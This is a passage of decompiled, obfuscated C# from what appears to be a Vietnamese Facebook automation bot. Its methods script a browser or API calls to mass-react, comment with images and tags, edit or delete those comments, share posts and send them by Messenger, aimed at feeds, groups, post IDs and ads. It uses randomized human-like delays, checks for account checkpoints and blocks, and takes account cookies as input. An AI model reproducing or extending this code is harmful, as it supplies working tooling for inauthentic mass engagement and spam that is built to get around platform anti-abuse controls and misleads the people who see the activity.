			text = "https://www.facebook.com/search/top/?q=" + GClass6.BE26A78F(a);
		}
		BF0FA302.method_6("link", text);
		return F92891B7(int_3, D684939F, a00DA00E_0, BF0FA302, string_2);
	}

	private int F92891B7(int DF8B89AE, string E8075AA7, A00DA00E a00DA00E_0, GClass8 gclass8_0, string string_2)
	{
		int num = 0;
		bool flag = false;
		try
		{
			string text = gclass8_0.method_1("link");
			int num2 = gclass8_0.method_4("cbbOptionsPost");
			int num3 = GClass6.F5939B1A(gclass8_0.method_4("nudSoLuongFrom", 1), gclass8_0.method_4("nudSoLuongTo", 1));
			int num4 = GClass6.F5939B1A(gclass8_0.method_4("nudThoiGianFrom", 30), gclass8_0.method_4("nudThoiGianTo", 30));
			if (num2 == 1)
			{
				num3 = 10000;
			}
			int num5 = gclass8_0.method_4("nudTimeFrom");
			int num6 = gclass8_0.method_4("nudTimeTo");
			gclass8_0.method_4("nudDelayFrom");
			gclass8_0.method_4("nudDelayTo");
			bool flag2 = gclass8_0.method_5("ckbInteract");
			int num7 = gclass8_0.method_4("nudPercentLike", 100);
			string text2 = gclass8_0.method_1("typeReaction", "Like");
			bool flag3 = gclass8_0.method_5("ckbComment");
			int num8 = gclass8_0.method_4("nudPercentCommentText", 100);
			List<string> list = gclass8_0.method_3("txtComment", gclass8_0.method_4("typeNganCach"));
			bool flag4 = gclass8_0.method_5("ckbSendAnh");
			int num9 = gclass8_0.method_4("nudPercentCommentImage", 100);
			string aF3E8FA = gclass8_0.method_1("txtAnh");
			bool flag5 = gclass8_0.method_5("ckbShareWall");
			int num10 = gclass8_0.method_4("nudPercentShareWall", 100);
			int num11 = 10;
			bool flag6 = gclass8_0.method_5("ckbDieuKien");
			List<string> list2 = gclass8_0.method_3("txtTuKhoa");
			if (flag6)
			{
				list2 = list2.Select((string string_0) => GClass6.smethod_65(string_0.ToLower())).ToList();
				num11 = gclass8_0.method_4("nudLuotToiDa", 50);
			}
			bool flag7 = gclass8_0.method_5("ckbFeedGroup");
			List<string> list3 = gclass8_0.method_3("txtIdNhom");
			if (flag7)
			{
				list3 = list3.Select((string string_0) => string_0.Trim()).ToList();
				num11 = gclass8_0.method_4("nudFeedGroupLuotToiDa", 50);
			}
			bool flag8 = gclass8_0.method_5("ckbPostAds");
			bool flag9;
			if (flag9 = gclass8_0.method_5("ckbFeedAds"))
			{
				num11 = gclass8_0.method_4("nudFeedAdsLuotToiDa", 50);
			}
			bool flag10 = gclass8_0.method_5("ckbClickXemThem");
			int b = gclass8_0.method_4("nudDelayXemThemFrom", 3);
			int bF3886AC = gclass8_0.method_4("nudDelayXemThemTo", 3);
			bool flag11 = gclass8_0.method_5("ckbClickXemAnh");
			int b2 = gclass8_0.method_4("nudDelayXemAnhFrom", 3);
			int bF3886AC2 = gclass8_0.method_4("nudDelayXemAnhTo", 3);
			while (true)
			{
				if (text != "")
				{
					a00DA00E_0.method_14(text);
					a00DA00E_0.method_40(2.0);
				}
				int num12 = a00DA00E_0.method_122();
				if (num12 == 1)
				{
					continue;
				}
				if (new List<int> { -3, -2, -1, 2 }.Contains(num12))
				{
					break;
				}
				int num13 = a00DA00E_0.C3250D05();
				if (num13 == 1)
				{
					if (!flag)
					{
						flag = true;
						a00DA00E_0.method_48();
						if (a00DA00E_0.B33FF529() == 1)
						{
							continue;
						}
					}
					a00DA00E_0.method_54();
					a00DA00E_0.E49C4AB9(300, 0);
				}
				if ((num2 == 0 && num3 == 0) || (num2 == 1 && num4 == 0))
				{
					break;
				}
				string text3 = "";
				switch (num13)
				{
				case 1:
					text3 = ((!flag8) ? a00DA00E_0.D817272A(0.0, new List<string> { "//*[@aria-posinset]", "//*[@role=\"complementary\"]", "//*[@id=\"watch_feed\"]/div/div[last()]/div[last()]/div/div/div" }) : "//*[@role=\"feed\"]//*[@role=\"article\"][.//span[@style=\"display: flex;\"]]");
					break;
				case 2:
					text3 = a00DA00E_0.D817272A(0.0, new List<string> { "//*[contains(@data-store, \"linkdata\")]", "//*[@id=\"MPhotoLowerContent\"]", "//*[@data-module-role=\"TOP_PUBLIC_POSTS\"]//*[@data-module-result-type=\"story\"]/div", "//*[contains(@data-sigil,\"feed-ufi-metadata\")]" });
					break;
				case 3:
					text3 = a00DA00E_0.D817272A(0.0, new List<string> { "//*[@id=\"BrowseResultsContainer\"]//article" });
					break;
				}
				if (text3 == "")
				{
					break;
				}
				List<string> list4 = new List<string>();
				int num14 = 0;
				int num15 = 10;
				int tickCount = Environment.TickCount;
				for (int i = 1; i <= num3 + num11 && !E638E032.smethod_3() && a00DA00E_0.method_122() == 0; i++)
				{
					string text4 = $"({text3})[{i}]";
					if (num13 == 3 && text.Contains("/search/posts"))
					{
						text4 = "(" + text3 + ")[1]";
					}
					if (!a00DA00E_0.method_28(text4))
					{
						bool flag12 = false;
						if (flag8 && i > 1)
						{
							for (int j = 0; j < 3; j++)
							{
								a00DA00E_0.F13AE93C(10000);
								if (a00DA00E_0.method_28(text4, 10.0))
								{
									flag12 = true;
									break;
								}
							}
						}
						else
						{
							a00DA00E_0.F13AE93C(10000);
							flag12 = a00DA00E_0.method_28(text4, 10.0);
						}
						if (!flag12)
						{
							break;
						}
					}
					if (flag6)
					{
						if (a00DA00E_0.int_5 == -1)
						{
							a00DA00E_0.int_5 = 0;
						}
						if (num2 == 0)
						{
							method_123(DF8B89AE, E8075AA7 + GClass18.EB2AF72C("Đang") + $" {string_2} ({num + 1}/{num3}), Lướt bài viết...");
						}
						else
						{
							method_123(DF8B89AE, E8075AA7 + GClass18.EB2AF72C("Đang") + $" {string_2} ({num + 1}), Lướt bài viết...");
						}
						string text5 = text4 + "//h3//a";
						if (num13 == 1)
						{
							text5 = a00DA00E_0.D817272A(0.0, new List<string>
							{
								text4 + "//h4",
								text4 + "//a/span/span"
							});
						}
						a00DA00E_0.method_20(text5, 2);
						string text6 = a00DA00E_0.B2906888(text5);
						text6 = GClass6.smethod_65(text6.ToLower());
						bool flag13 = true;
						foreach (string item in list2)
						{
							if (text6.Contains(item))
							{
								flag13 = false;
								break;
							}
						}
						if (flag13)
						{
							if (num13 == 1 && i % 12 == 0)
							{
								a00DA00E_0.F49F5326();
								num11 -= i;
								i = 0;
							}
							continue;
						}
						a00DA00E_0.int_5++;
					}
					if (flag7)
					{
						if (num2 == 0)
						{
							method_123(DF8B89AE, E8075AA7 + GClass18.EB2AF72C("Đang") + $" {string_2} ({num + 1}/{num3}), Lướt bài viết...");
						}
						else
						{
							method_123(DF8B89AE, E8075AA7 + GClass18.EB2AF72C("Đang") + $" {string_2} ({num + 1}), Lướt bài viết...");
						}
						a00DA00E_0.method_20(text4, 2);
						bool flag14 = true;
						string text7 = a00DA00E_0.method_10(text4);
						foreach (string item2 in list3)
						{
							if (text7.Contains("/groups/" + item2 + "/?hoisted_section_header_type=recently_seen"))
							{
								flag14 = false;
								break;
							}
						}
						if (flag14)
						{
							if (num13 == 1 && i % 12 == 0)
							{
								a00DA00E_0.F49F5326();
								num11 -= i;
								i = 0;
							}
							continue;
						}
					}
					if (flag9)
					{
						if (num2 == 0)
						{
							method_123(DF8B89AE, E8075AA7 + GClass18.EB2AF72C("Đang") + $" {string_2} ({num + 1}/{num3}), Lướt bài viết...");
						}
						else
						{
							method_123(DF8B89AE, E8075AA7 + GClass18.EB2AF72C("Đang") + $" {string_2} ({num + 1}), Lướt bài viết...");
						}
						bool flag15 = false;
						string text8 = text4 + "//a[contains(@attributionsrc,\"/privacy_sandbox/comet/register/source/\")][.//span/span/span]";
						if (a00DA00E_0.method_28(text8))
						{
							a00DA00E_0.method_20(text8, 2);
							a00DA00E_0.C819502E(text8);
							flag15 = a00DA00E_0.method_28(text4 + "//a[contains(@href,\"/ads/about/\")]");
						}
						else
						{
							a00DA00E_0.method_20(text4, 2);
							flag15 = a00DA00E_0.method_28(text4 + "//span[text()='Sponsored']");
						}
						if (!flag15)
						{
							if (num13 == 1 && i % 12 == 0)
							{
								a00DA00E_0.F49F5326();
								num11 -= i;
								i = 0;
							}
							continue;
						}
					}
					if (num13 == 3 && text.Contains("/search/posts"))
					{
						string text9 = a00DA00E_0.method_16("let arrId = ''; document.querySelectorAll('#BrowseResultsContainer article [id^=\"like_\"]').forEach(e => arrId+=e.getAttribute('id').replace('like_','')+','); return arrId");
						List<string> first = text9.Split(new char[1] { ',' }, StringSplitOptions.RemoveEmptyEntries).ToList();
						text9 = first.Except(list4).FirstOrDefault();
						if (string.IsNullOrEmpty(text9))
						{
							if (a00DA00E_0.F51C9FAA("#see_more_pager a"))
							{
								i--;
								continue;
							}
							break;
						}
						list4.Add(text9);
						a00DA00E_0.method_19("//*[@id=\"like_" + text9 + "\"]/following-sibling::a[contains(@href,'#footer_action_list')]");
						a00DA00E_0.method_40(2.0);
					}
					a00DA00E_0.method_20(text4);
					if (num5 > 0 && num6 > 0)
					{
						if (a00DA00E_0.method_13().Contains("facebook.com/watch"))
						{
							if (num13 == 2)
							{
								a00DA00E_0.method_19(text4 + "//div[contains(@data-sigil,\"playInlineVideo\")]");
								a00DA00E_0.method_40(1.0);
							}
							a00DA00E_0.method_21(text4 + "//video");
							a00DA00E_0.method_40(1.0);
						}
						if (num2 == 0)
						{
							D6AECB1B(DF8B89AE, E8075AA7 + GClass18.EB2AF72C("Đang") + string.Format(" {0} ({1}/{2}), {3} {{time}}s...", string_2, num + 1, num3, GClass18.EB2AF72C("Xem bài viết")), num5, num6);
						}
						else
						{
							D6AECB1B(DF8B89AE, E8075AA7 + GClass18.EB2AF72C("Đang") + string.Format(" {0} ({1}), {2} {{time}}s...", string_2, num + 1, GClass18.EB2AF72C("Xem bài viết")), num5, num6);
						}
					}
					if (flag10 && a00DA00E_0.method_28(text4 + "//div[text()=\"See more\"]"))
					{
						a00DA00E_0.method_19(text4 + "//div[text()=\"See more\"]");
						a00DA00E_0.method_41(b, bF3886AC);
					}
					if (flag11 && a00DA00E_0.method_28(text4 + "//*[contains(@href,\"/photo/\")]"))
					{
						a00DA00E_0.method_19(text4 + "//*[contains(@href,\"/photo/\")]");
						a00DA00E_0.method_41(b2, bF3886AC2);
						a00DA00E_0.method_15();
					}
					bool flag16 = true;
					if (flag2 && GClass6.FF81B999(num7))
					{
						if (num2 == 0)
						{
							method_123(DF8B89AE, E8075AA7 + GClass18.EB2AF72C("Đang") + string.Format(" {0} ({1}/{2}), {3}...", string_2, num + 1, num3, GClass18.EB2AF72C("Tha\u0309 ca\u0309m xu\u0301c")));
						}
						else
						{
							method_123(DF8B89AE, E8075AA7 + GClass18.EB2AF72C("Đang") + string.Format(" {0} ({1}), {2}...", string_2, num + 1, GClass18.EB2AF72C("Tha\u0309 ca\u0309m xu\u0301c")));
						}
						GClass8 gClass = new GClass8();
						string text10 = text2.Split(new char[1] { '|' }, StringSplitOptions.RemoveEmptyEntries).ToList().smethod_7();
						gClass.method_6("reaction", text10);
						gClass.method_6("postAds", flag8);
						if (!a00DA00E_0.D79CD009(num13, gClass, (num13 == 3) ? 1 : i))
						{
							flag16 = false;
						}
						if (a00DA00E_0.Boolean_6)
						{
							break;
						}
					}
					if (flag3 || flag4)
					{
						bool flag17 = flag3 && GClass6.FF81B999(num8);
						bool flag18 = flag4 && GClass6.FF81B999(num9);
						if (flag17 || flag18)
						{
							if (num2 == 0)
							{
								method_123(DF8B89AE, E8075AA7 + GClass18.EB2AF72C("Đang") + $" {string_2} ({num + 1}/{num3}), Comment...");
							}
							else
							{
								method_123(DF8B89AE, E8075AA7 + GClass18.EB2AF72C("Đang") + $" {string_2} ({num + 1}), Comment...");
							}
							GClass8 gClass2 = new GClass8();
							if (flag17)
							{
								string text11 = list.smethod_7();
								gClass2.method_6("content", text11);
							}
							if (flag18)
							{
								List<string> list5 = GClass6.D32638B4(aF3E8FA);
								string text12 = list5.smethod_7();
								gClass2.method_6("image", text12);
							}
							bool flag19 = gclass8_0.method_5("ckbDeleteComment");
							int num16 = gclass8_0.method_4("nudDelayDeleteFrom");
							int num17 = gclass8_0.method_4("nudDelayDeleteTo");
							gClass2.method_6("ckbDeleteComment", flag19);
							gClass2.method_6("nudDelayDeleteFrom", num16);
							gClass2.method_6("nudDelayDeleteTo", num17);
							gClass2.method_6("postAds", flag8);
							a00DA00E_0.E9924C9B(num13, gClass2, (num13 == 3) ? 1 : i);
							if (a00DA00E_0.Boolean_6)
							{
								break;
							}
						}
					}
					if (flag5 && GClass6.FF81B999(num10))
					{
						if (num2 == 0)
						{
							method_123(DF8B89AE, E8075AA7 + GClass18.EB2AF72C("Đang") + $" {string_2} ({num + 1}/{num3}), Share wall...");
						}
						else
						{
							method_123(DF8B89AE, E8075AA7 + GClass18.EB2AF72C("Đang") + $" {string_2} ({num + 1}), Share wall...");
						}
						GClass8 gClass3 = new GClass8();
						gClass3.method_6("postAds", flag8);
						bool flag20 = a00DA00E_0.DFB5F58D(num13, gClass3, (num13 == 3) ? 1 : i);
						if (a00DA00E_0.Boolean_6)
						{
							break;
						}
						if (flag20 && num13 == 1 && !a00DA00E_0.method_13().Contains("facebook.com/watch/"))
						{
							i++;
						}
					}
					if (!flag16)
					{
						num14++;
						if (num14 >= num15)
						{
							break;
						}
					}
					else
					{
						num14 = 0;
						num++;
						a00DA00E_0.method_54();
						if (num >= num3)
						{
							break;
						}
					}
					if (num2 != 1 || Environment.TickCount - tickCount < num4 * 1000)
					{
						if (num13 == 3 && text.Contains("/search/posts"))
						{
							a00DA00E_0.method_14(text);
							a00DA00E_0.method_40(2.0);
						}
						continue;
					}
					break;
				}
				break;
			}
		}
		catch
		{
		}
		if (flag)
		{
			a00DA00E_0.method_49();
		}
		return num;
	}

	public int method_89(ref int int_3, ref int BF15BB85, int int_4, string string_2, A00DA00E a00DA00E_0, GClass8 gclass8_0, string EE134A16, string string_3)
	{
		int fCAC748E = gclass8_0.method_4("nudTimeFrom");
		int e29F = gclass8_0.method_4("nudTimeTo");
		int fCAC748E2 = gclass8_0.method_4("nudDelayFrom");
		int e29F2 = gclass8_0.method_4("nudDelayTo");
		int num = gclass8_0.method_4("nudSoLuongUidFrom");
		int int_5 = gclass8_0.method_4("nudSoLuongUidTo");
		bool flag = gclass8_0.method_5("ckbTuDongXoa");
		bool flag2 = gclass8_0.method_5("ckbUuTienMbasic");
		bool flag3 = gclass8_0.method_5("ckbInteract");
		string text = gclass8_0.method_1("typeReaction", "Like");
		bool flag4 = gclass8_0.method_5("ckbComment");
		bool flag5 = gclass8_0.method_5("ckbAutoDeleteComment");
		bool flag6 = gclass8_0.method_5("ckbTag");
		int num2 = gclass8_0.method_4("nudSoLuongTagFrom");
		int int_6 = gclass8_0.method_4("nudSoLuongTagTo");
		int num3 = gclass8_0.method_4("typeComment");
		bool flag7 = gclass8_0.method_5("ckbSendAnh");
		string aF3E8FA = gclass8_0.method_1("txtAnh");
		gclass8_0.method_5("ckbSendVideo");
		gclass8_0.method_1("txtVideo");
		List<string> list = gclass8_0.method_3("txtIdPost");
		bool flag8 = gclass8_0.method_5("ckbRunAPI");
		bool flag9 = gclass8_0.method_5("ckbChiTagTenViet");
		bool flag10 = gclass8_0.method_5("ckbShareWall");
		bool flag11 = gclass8_0.method_5("ckbAutoDeleteContentShare");
		bool flag12 = gclass8_0.method_5("ckbShareMess");
		int num4 = gclass8_0.method_4("nudSoLuongMessFrom");
		int num5 = gclass8_0.method_4("nudSoLuongMessTo");
		int num6 = gclass8_0.method_4("nudDelayMessFrom");
		int num7 = gclass8_0.method_4("nudDelayMessTo");
		bool flag13 = gclass8_0.method_5("ckbAutoDeleteContentShareMess");
		List<string> list2 = gclass8_0.method_3("txtCommentEdit", gclass8_0.method_4("cbbTuyChonNoiDungEdit"));
		if (flag4)
		{
			int_3 = 0;
		}
		if (flag10)
		{
			BF15BB85 = 0;
		}
		int num8 = 0;
		bool flag14 = false;
		try
		{
			if (GClass6.A634CC94(text.Replace("|", "")))
			{
				List<string> list3 = new List<string> { "Like", "Love", "Care", "Haha", "Wow", "Sad", "Angry" };
				for (int i = 0; i < list3.Count; i++)
				{
					text = text.Replace(i.ToString(), list3[i]);
				}
			}
			List<string> bC0244B = new List<string>();
			List<string> list4 = new List<string>();
			if (flag7)
			{
				bC0244B = GClass6.D32638B4(aF3E8FA);
				list4 = EAB8FD20(bC0244B);
			}
			List<string> list5 = new List<string>();
			if (flag6)
			{
				list5 = a00DA00E_0.method_52(flag9 ? 1 : 0);
			}
			List<string> list6 = new List<string>();
			string text2 = "";
			int num9 = GClass6.F5939B1A(num, int_5);
			if (list.Count < num9)
			{
				num9 = list.Count;
			}
			bool flag15;
			if (!(flag15 = list.Where((string string_0) => string_0.Contains("|")).Count() > 0))
			{
				list = AF9ED70D.smethod_0(list);
				goto IL_0433;
			}
			lock (dictionary_22)
			{
				if (!dictionary_22.ContainsKey(string_3))
				{
					dictionary_22.Add(string_3, new Dictionary<string, int>());
					for (int j = 0; j < list.Count; j++)
					{
						string[] array = list[j].Split('|');
						int value = 1;
						string key = list[j];
						if (array.Length > 1)
						{
							try
							{
								value = Convert.ToInt32(array[0]);
							}
							catch
							{
							}
							key = array[1];
						}
						dictionary_22[string_3].Add(key, value);
					}
				}
			}
			if (dictionary_22[string_3].Count != 0)
			{
				goto IL_0433;
			}
			goto end_IL_0206;
			IL_0433:
			for (int k = 0; k < num9; k++)
			{
				if (flag15)
				{
					lock (dictionary_22[string_3])
					{
						text2 = "";
						foreach (KeyValuePair<string, int> item3 in dictionary_22[string_3])
						{
							if (!list6.Contains(item3.Key) && item3.Value > 0)
							{
								text2 = item3.Key;
								dictionary_22[string_3][text2]--;
								break;
							}
						}
						if (string.IsNullOrEmpty(text2))
						{
							break;
						}
						list6.Add(text2);
						goto IL_13de;
					}
				}
				if (flag)
				{
					lock (dictionary_12)
					{
						if (dictionary_12[string_3].Count == 0)
						{
							break;
						}
						text2 = dictionary_12[string_3][E638E032.random_0.Next(0, dictionary_12[string_3].Count)];
						dictionary_12[string_3].Remove(text2);
						goto IL_13de;
					}
				}
				text2 = list[k];
				goto IL_13de;
				IL_07b7:
				string newValue = GClass7.smethod_1(a00DA00E_0);
				string text3 = text3.Replace("[u]", newValue);
				if (!a00DA00E_0.method_98(text2, text3))
				{
					if (flag15)
					{
						lock (dictionary_22[string_3])
						{
							dictionary_22[string_3][text2]++;
						}
					}
					if (a00DA00E_0.BBABFCAB == "")
					{
						return 0;
					}
					if (a00DA00E_0.method_3())
					{
						return -2;
					}
					if (a00DA00E_0.method_94())
					{
						return -4;
					}
					string text4 = a00DA00E_0.method_13();
					if (text4.Contains("1501092823525282") || text4.Contains("828281030927956") || (text4.Contains("facebook.com/nt/screen/?params=") && text4.Contains("checkpoint")))
					{
						return 0;
					}
				}
				else
				{
					int_3++;
				}
				goto IL_08b6;
				IL_13de:
				if (flag8 && (flag3 || flag4 || flag10))
				{
					if (flag3)
					{
						method_123(int_4, string_2 + GClass18.EB2AF72C("Đang") + string.Format(" {0} ({1}/{2}): {3}...", EE134A16, num8 + 1, num9, GClass18.EB2AF72C("Tha\u0309 ca\u0309m xu\u0301c")));
						string text5 = text.Split(new char[1] { '|' }, StringSplitOptions.RemoveEmptyEntries).ToList().smethod_7()
							.ToLower();
						string text6 = GClass6.A6980434($"Reaction('{a00DA00E_0.method_35()}', '{a00DA00E_0.EE932202()}', '{a00DA00E_0.String_9}', {a00DA00E_0.Int32_1}, '{text2}', '{text5.ToLower()}')");
						if (text6 == "fb_blocked")
						{
							return -4;
						}
					}
					if (flag4)
					{
						method_123(int_4, string_2 + GClass18.EB2AF72C("Đang") + $" {EE134A16} ({num8 + 1}/{num9}): Comment...");
						text3 = "";
						lock (dictionary_3)
						{
							if (dictionary_3[string_3].Count != 0)
							{
								goto IL_0745;
							}
							if (flag5)
							{
								break;
							}
							dictionary_3[string_3] = EAB8FD20(dictionary_4[string_3]);
							goto IL_0745;
							IL_0745:
							text3 = ((num3 != 0) ? dictionary_3[string_3][E638E032.random_0.Next(0, dictionary_3[string_3].Count)] : dictionary_3[string_3][0]);
							dictionary_3[string_3].Remove(text3);
							goto IL_07b7;
						}
					}
					goto IL_08b6;
				}
				string text7 = $" {EE134A16} ({num8 + 1}/{num9}):";
				while (true)
				{
					if (!flag2)
					{
						a00DA00E_0.method_14(a00DA00E_0.DA29D8AA(text2));
					}
					else
					{
						a00DA00E_0.method_14(a00DA00E_0.DA29D8AA(text2, "https://mbasic.facebook.com"));
					}
					int num10 = a00DA00E_0.method_122();
					if (num10 == 1)
					{
						continue;
					}
					if (new List<int> { -3, -2, -1, 2 }.Contains(num10))
					{
						return -1;
					}
					bool flag16 = false;
					int num11 = a00DA00E_0.C3250D05();
					if (num11 == 1)
					{
						if (!flag14)
						{
							flag14 = true;
							a00DA00E_0.method_48();
							if (a00DA00E_0.B33FF529() == 1)
							{
								continue;
							}
						}
						if (a00DA00E_0.method_28("video") && !a00DA00E_0.method_13().Contains("facebook.com/reel") && !a00DA00E_0.method_28("[role=\"dialog\"]"))
						{
							flag16 = true;
							a00DA00E_0.method_20("video");
							a00DA00E_0.method_17("video");
							a00DA00E_0.method_40(1.0);
						}
					}
					else if (num11 == 2)
					{
						if (a00DA00E_0.D817272A(5.0, new List<string> { "[data-sigil=\"m-feed-voice-subtitle\"]", "[data-sigil=\"timestamp\"]" }) == "")
						{
							break;
						}
						if (a00DA00E_0.F9AC8B01("[data-sigil=\"m-feed-voice-subtitle\"] > a") > 1)
						{
							a00DA00E_0.F51C9FAA("[data-sigil=\"m-feed-voice-subtitle\"] > a");
							a00DA00E_0.method_40(2.0);
						}
						if (a00DA00E_0.method_28("[data-sigil=\"m-video-play-button playInlineVideo\"]"))
						{
							a00DA00E_0.method_20("[data-sigil=\"m-video-play-button playInlineVideo\"]");
							a00DA00E_0.method_17("[data-sigil=\"playInlineVideo\"]");
							a00DA00E_0.method_40(1.0);
							a00DA00E_0.method_17("[data-sigil=\"playInlineVideo\"]");
							a00DA00E_0.method_40(1.0);
						}
					}
					D6AECB1B(int_4, string_2 + GClass18.EB2AF72C("Đang") + text7 + " Xem bài viết, đơ\u0323i {time}s...", fCAC748E, e29F);
					if (flag16 && a00DA00E_0.method_28("[aria-hidden=\"false\"][aria-label=\"Close\"]"))
					{
						a00DA00E_0.F51C9FAA("[aria-hidden=\"false\"][aria-label=\"Close\"]");
						a00DA00E_0.method_40(2.0);
					}
					if (flag3)
					{
						method_123(int_4, string_2 + GClass18.EB2AF72C("Đang") + text7 + " " + GClass18.EB2AF72C("Tha\u0309 ca\u0309m xu\u0301c") + "...");
						string text8 = text.Split(new char[1] { '|' }, StringSplitOptions.RemoveEmptyEntries).ToList().smethod_7();
						GClass8 gClass = new GClass8();
						gClass.method_6("reaction", text8);
						a00DA00E_0.D79CD009(num11, gClass, 1);
					}
					if (!(flag4 || flag7))
					{
						goto IL_10f2;
					}
					string text9 = "";
					string text10 = "";
					GClass8 gClass2 = new GClass8();
					method_123(int_4, string_2 + GClass18.EB2AF72C("Đang") + text7 + " Comment...");
					if (flag7)
					{
						if (list4.Count == 0)
						{
							list4 = EAB8FD20(bC0244B);
						}
						text10 = list4[E638E032.random_0.Next(0, list4.Count)];
						list4.Remove(text10);
						gClass2.method_6("image", text10);
					}
					if (!flag4)
					{
						goto IL_0f6f;
					}
					lock (dictionary_3)
					{
						if (dictionary_3[string_3].Count != 0)
						{
							goto IL_0e75;
						}
						if (!flag5)
						{
							dictionary_3[string_3] = EAB8FD20(dictionary_4[string_3]);
							goto IL_0e75;
						}
						goto end_IL_0e27;
						IL_0e75:
						text9 = ((num3 != 1) ? dictionary_3[string_3][0] : dictionary_3[string_3][E638E032.random_0.Next(0, dictionary_3[string_3].Count)]);
						dictionary_3[string_3].Remove(text9);
						goto IL_0ee7;
						end_IL_0e27:;
					}
					goto end_IL_0206;
					IL_0ee7:
					if (flag6)
					{
						string text11 = "";
						int num12 = GClass6.F5939B1A(num2, int_6);
						for (int l = 0; l < num12; l++)
						{
							if (list5.Count == 0)
							{
								break;
							}
							text11 = list5[E638E032.random_0.Next(0, list5.Count)];
							list5.Remove(text11);
							text9 = text9 + " @[" + text11 + ":]";
						}
					}
					string newValue2 = GClass7.smethod_1(a00DA00E_0);
					text9 = text9.Replace("[u]", newValue2);
					goto IL_0f6f;
					IL_0f6f:
					gClass2.method_6("content", text9);
					gClass2.method_6("ckbDeleteComment", gclass8_0.method_5("ckbDeleteComment"));
					gClass2.method_6("nudDelayDeleteFrom", gclass8_0.method_4("nudDelayDeleteFrom"));
					gClass2.method_6("nudDelayDeleteTo", gclass8_0.method_4("nudDelayDeleteTo"));
					gClass2.method_6("ckbEditComment", gclass8_0.method_5("ckbEditComment"));
					gClass2.method_6("nudDelayEditFrom", gclass8_0.method_4("nudDelayEditFrom"));
					gClass2.method_6("nudDelayEditTo", gclass8_0.method_4("nudDelayEditTo"));
					gClass2.method_6("contentEdit", list2.smethod_7());
					if (a00DA00E_0.E9924C9B(num11, gClass2, 1))
					{
						int_3++;
					}
					else
					{
						if (flag15)
						{
							lock (dictionary_22[string_3])
							{
								dictionary_22[string_3][text2]++;
							}
						}
						lock (dictionary_3)
						{
							dictionary_3[string_3].Add(text9);
						}
					}
					if (a00DA00E_0.method_94())
					{
						return -4;
					}
					goto IL_10f2;
					IL_10f2:
					if (flag10)
					{
						string item = "";
						method_123(int_4, string_2 + GClass18.EB2AF72C("Đang") + text7 + " Share wall...");
						lock (dictionary_5)
						{
							if (dictionary_5[string_3].Count == 0 && !flag11)
							{
								dictionary_5[string_3] = EAB8FD20(dictionary_6[string_3]);
							}
							if (dictionary_5[string_3].Count > 0)
							{
								item = dictionary_5[string_3][E638E032.random_0.Next(0, dictionary_5[string_3].Count)];
								dictionary_5[string_3].Remove(item);
							}
						}
						GClass8 gClass3 = new GClass8();
						gClass3.method_6("content", item);
						if (a00DA00E_0.DFB5F58D(num11, gClass3, 1))
						{
							BF15BB85++;
						}
						else if (flag15)
						{
							lock (dictionary_22[string_3])
							{
								dictionary_22[string_3][text2]++;
							}
						}
						if (a00DA00E_0.method_94())
						{
							return -4;
						}
					}
					if (flag12)
					{
						string item2 = "";
						method_123(int_4, string_2 + GClass18.EB2AF72C("Đang") + text7 + " Share wall...");
						lock (dictionary_7)
						{
							if (dictionary_7[string_3].Count == 0 && !flag13)
							{
								dictionary_7[string_3] = EAB8FD20(dictionary_8[string_3]);
							}
							if (dictionary_7[string_3].Count > 0)
							{
								item2 = dictionary_7[string_3].smethod_7();
								dictionary_7[string_3].Remove(item2);
							}
						}
						GClass8 gClass4 = new GClass8();
						gClass4.method_6("content", item2);
						gClass4.method_6("soLuongFrom", num4);
						gClass4.method_6("soLuongTo", num5);
						gClass4.method_6("delayFrom", num6);
						gClass4.method_6("delayTo", num7);
						a00DA00E_0.method_100(num11, gClass4, 1);
						if (a00DA00E_0.method_94())
						{
							return -4;
						}
					}
					D6AECB1B(int_4, string_2 + GClass18.EB2AF72C("Đang") + text7 + " đơ\u0323i {time}s...", fCAC748E2, e29F2);
					num8++;
					break;
				}
				continue;
				IL_08b6:
				if (flag10)
				{
					string text12 = "";
					method_123(int_4, string_2 + GClass18.EB2AF72C("Đang") + $" {EE134A16} ({num8 + 1}/{num9}): Share wall...");
					lock (dictionary_5)
					{
						if (dictionary_5[string_3].Count == 0 && !flag11)
						{
							dictionary_5[string_3] = EAB8FD20(dictionary_6[string_3]);
						}
						if (dictionary_5[string_3].Count > 0)
						{
							text12 = dictionary_5[string_3][E638E032.random_0.Next(0, dictionary_5[string_3].Count)];
							dictionary_5[string_3].Remove(text12);
						}
					}
					if (a00DA00E_0.method_99(text2, text12))
					{
						BF15BB85++;
					}
					else if (flag15)
					{
						lock (dictionary_22[string_3])
						{
							dictionary_22[string_3][text2]++;
						}
					}
					if (a00DA00E_0.method_94())
					{
						return -4;
					}
				}
				num8++;
				D6AECB1B(int_4, string_2 + GClass18.EB2AF72C("Đang") + $" {EE134A16} ({num8}/{num9}), đơ\u0323i {{time}}s...", fCAC748E2, e29F2);
			}
			end_IL_0206:;
		}
		catch
		{
			num8 = -1;
		}
		if (flag14)
		{
			a00DA00E_0.method_49();
		}
		return num8;
	}

	public int D6061C0D(int int_3, string string_2, A00DA00E a00DA00E_0, GClass8 C51D3214, string A9120D2B, string string_3)
	{
		C51D3214.method_4("nudTimeFrom");
		C51D3214.method_4("nudTimeTo");
		C51D3214.method_4("nudDelayFrom");
		C51D3214.method_4("nudDelayTo");
		C51D3214.method_4("nudSoLuongUidFrom");
		C51D3214.method_4("nudSoLuongUidTo");
		C51D3214.method_5("ckbTuDongXoa");
		C51D3214.method_5("ckbUuTienMbasic");
		C51D3214.method_3("txtIdPost");
		C51D3214.method_3("txtCommentEdit", C51D3214.method_4("cbbTuyChonNoiDungEdit"));
		return 0;
	}

	public int EE04DA8C(ref string string_2, int B6802313, string BF1529BC, A00DA00E a00DA00E_0, GClass8 gclass8_0, string string_3, string string_4)
	{
		int bA38C = gclass8_0.method_4("nudSoLuongFrom", 1);
		int f6183B = gclass8_0.method_4("nudSoLuongTo", 1);
		int fCAC748E = gclass8_0.method_4("nudDelayFrom", 3);
		int e29F = gclass8_0.method_4("nudDelayTo", 5);
		List<string> collection = gclass8_0.method_3("txtCatagory");
		string text = gclass8_0.method_1("txtToCookie");
		bool flag = gclass8_0.method_5("ckbAutoDeleteContent");
		List<string> list = new List<string>();
		List<string> list2 = new List<string>(collection);
		int num = a00DA00E_0.D9AD2D17(bA38C, f6183B);
		string text2 = Regex.Match(text, "c_user=(\\d+)").Groups[1].Value;
		if (text2 == "" && GClass6.A634CC94(text))
		{
			text2 = text;
		}
		int num2 = 0;
		int num3 = 0;
		int num4 = 0;
		int num5 = 2;
		for (int i = 0; i < num + 10; i++)
		{
